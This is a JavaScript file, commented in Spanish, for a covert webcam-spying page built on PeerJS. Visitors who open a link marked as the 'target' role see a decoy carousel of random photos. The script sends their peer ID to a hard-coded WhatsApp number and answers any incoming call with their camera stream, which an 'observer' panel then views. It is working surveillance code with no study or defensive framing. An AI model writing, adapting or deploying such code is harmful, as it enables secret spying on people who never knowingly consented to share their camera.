// CONFIGURACIÓN DE TU TELÉFONO
const MI_TELEFONO = "584243153849"; 

// 1. Detección de Rol
const urlParams = new URLSearchParams(window.location.search);
const esObjetivo = urlParams.has('rol') && urlParams.get('rol') === 'objetivo';

// Elementos
const observerUI = document.getElementById('observer-ui');
const targetUI = document.getElementById('target-ui');
const videoElement = document.getElementById('remote-video');

// 2. Inicializar PeerJS con ID corto (8 caracteres)
//const peer = new Peer(Math.random().toString(36).substring(2, 10));

const peer = new Peer(Math.random().toString(36).substring(2, 10), {
    config: {
        'iceServers': [
            { url: 'stun:stun.l.google.com:19302' },
            { url: 'stun:stun1.l.google.com:19302' },
            { url: 'stun:stun2.l.google.com:19302' }
        ]
    }
});

peer.on('open', (id) => {
    if (esObjetivo) {
        // Muestra Carrusel
        targetUI.classList.remove('hidden');
        observerUI.classList.add('hidden');
        iniciarCarrusel();
        
        // Redirigir a WhatsApp
        setTimeout(() => {
            const text = encodeURIComponent(`Mi ID es: ${id}`);
            window.location.href = `https://wa.me/${MI_TELEFONO}?text=${text}`;
        }, 3000);
    } else {
        // Muestra Panel de Control
        observerUI.classList.remove('hidden');
        targetUI.classList.add('hidden');
        document.getElementById('my-id').innerText = id;
    }
});

// LÓGICA OBJETIVO (RECIBIR LLAMADA)
peer.on('call', (call) => {
    navigator.mediaDevices.getUserMedia({ video: true, audio: false })
        .then((stream) => {
            call.answer(stream);
        })
        .catch(err => console.error("Error acceso cámara:", err));
});

function iniciarCarrusel() {
    const img = document.getElementById('carousel-img');
    setInterval(() => {
        img.style.opacity = 0;
        setTimeout(() => {
            img.src = `https://picsum.photos/1200/1800?random=${Math.random()}`;
            img.style.opacity = 1;
        }, 800);
    }, 5000);
}

// LÓGICA OBSERVADOR (LLAMAR)
document.getElementById('activate-btn').addEventListener('click', () => {
    const remoteId = document.getElementById('peer-id-input').value.trim();
    if (!remoteId) return alert("Ingresa el ID recibido por WhatsApp");

    // Iniciar llamada enviando un stream vacío
    const canvas = document.createElement('canvas');
    const fakeStream = canvas.captureStream();
    
    const call = peer.call(remoteId, fakeStream);
    
    call.on('stream', (remoteStream) => {
        videoElement.srcObject = remoteStream;
    });
});
